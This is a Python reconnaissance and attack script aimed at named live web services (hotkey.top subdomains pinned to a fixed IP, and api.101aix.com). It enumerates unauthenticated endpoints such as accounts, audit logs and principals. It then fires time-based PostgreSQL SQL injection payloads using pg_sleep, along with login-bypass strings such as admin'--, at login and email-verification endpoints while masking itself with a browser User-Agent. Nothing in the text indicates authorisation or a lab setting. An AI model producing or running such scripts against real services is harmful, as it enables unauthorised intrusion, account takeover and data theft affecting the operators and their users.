import subprocess, json, time
HOSTS_RESOLVE = {"g.hotkey.top": "205.209.110." "82", "a.hotkey.top": "205.209.110." "82", "ast0.hotkey.top": "205.209.110." "82"}
def sh(cmd, t=40):
    p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t)
    return (p.stdout or "") + (p.stderr or "")
def post(host, path, body):
    data = json.dumps(body)
    cmd = f"curl -s -k --max-time 30 --resolve {host}:443:{HOSTS_RESOLVE[host]} -X POST 'https://{host}{path}' -H 'Content-Type: application/json' -H 'User-Agent: Mozilla/5.0' -d '{data}' -w '\\nCODE:%{{http_code}} TIME:%{{time_total}}'"
    return sh(cmd, 40)
def get(host, path):
    cmd = f"curl -s -k --max-time 30 --resolve {host}:443:{HOSTS_RESOLVE[host]} 'https://{host}{path}' -H 'User-Agent: Mozilla/5.0' -w '\\nCODE:%{{http_code}} TIME:%{{time_total}}'"
    return sh(cmd, 40)
print("=== g.hotkey.top anonymous endpoints")
for p in ["/api/health", "/api/turnstile-config", "/api/announcements", "/api/auth/google/url", "/api/domains", "/api/accounts?q=test&page=1&page_size=5", "/api/audit-logs?q=test", "/api/principals"]:
    print(p, "->", get("g.hotkey.top", p)[:300].replace("\n", " "), flush=True)
print("=== g.hotkey.top login baseline (wrong creds)")
print(post("g.hotkey.top", "/api/login", {"username": "zztest1", "password": "zzpass1"})[:300].replace("\n", " "), flush=True)
print("=== g.hotkey.top login SQLi timing (pg)")
payloads = [
    ("u1", "' OR 1=(SELECT 1 FROM pg_sleep(4))-- ", "zzpass1"),
    ("u2", "' OR 1=(SELECT 1 FROM pg_sleep(4))--", "zzpass1"),
    ("u3", "zztest3", "' OR 1=(SELECT 1 FROM pg_sleep(4))-- "),
    ("u4", "zztest4'; SELECT pg_sleep(4);--", "zzpass1"),
    ("u5", "zztest5'||(SELECT '' FROM pg_sleep(4))||'", "zzpass1"),
    ("u6", "zztest6", "'||(SELECT '' FROM pg_sleep(4))||'"),
    ("u7", "' OR '1'='1'-- ", "zzpass1"),
    ("u8", "admin'-- ", "zzpass1"),
    ("u9", "admin' OR '1'='1'-- ", "x"),
]
for tag, u, pw in payloads:
    r = post("g.hotkey.top", "/api/login", {"username": u, "password": pw})
    tail = r[-120:].replace("\n", " ")
    print(tag, repr(u)[:60], "->", r[:160].replace("\n", " "), "|", tail, flush=True)
print("=== baseline again")
print(post("g.hotkey.top", "/api/login", {"username": "zztest2", "password": "zzpass2"})[:300].replace("\n", " "), flush=True)
print("=== a.hotkey.top / ast0.hotkey.top login endpoints")
for h in ["a.hotkey.top", "ast0.hotkey.top"]:
    for p in ["/api/health", "/api/login", "/api/status"]:
        if p == "/api/login":
            print(h, p, post(h, p, {"username": "zztest1", "password": "zzpass1"})[:200].replace("\n", " "), flush=True)
        else:
            print(h, p, get(h, p)[:200].replace("\n", " "), flush=True)
print("=== api.101aix.com New API login SQLi timing")
for tag, u, pw in [("b", "zztest1", "zzpass1"), ("p1", "' OR 1=(SELECT 1 FROM pg_sleep(4))-- ", "zzpass1"), ("p2", "zztest2", "' OR 1=(SELECT 1 FROM pg_sleep(4))-- "), ("p3", "zztest3'; SELECT pg_sleep(4);--", "zzpass1")]:
    r = sh(f"curl -s -m 30 -X POST 'https://api.101aix.com/api/user/login' -H 'Content-Type: application/json' -H 'User-Agent: Mozilla/5.0' -d '{json.dumps({'username':u,'password':pw})}' -w '\\nCODE:%{{http_code}} TIME:%{{time_total}}'", 40)
    print(tag, "->", r[:200].replace("\n", " "), "|", r[-80:].replace("\n", " "), flush=True)
print("=== api.101aix.com verification email SQLi")
for tag, e in [("b", "a@b.com"), ("p", "a@b.com' OR 1=(SELECT 1 FROM pg_sleep(4))-- ")]:
    r = sh(f"curl -s -m 30 'https://api.101aix.com/api/verification?email={e}&code=123456' -H 'User-Agent: Mozilla/5.0' -w '\\nCODE:%{{http_code}} TIME:%{{time_total}}'", 40)
    print(tag, "->", r[:300].replace("\n", " "), "|", r[-80:].replace("\n", " "), flush=True)
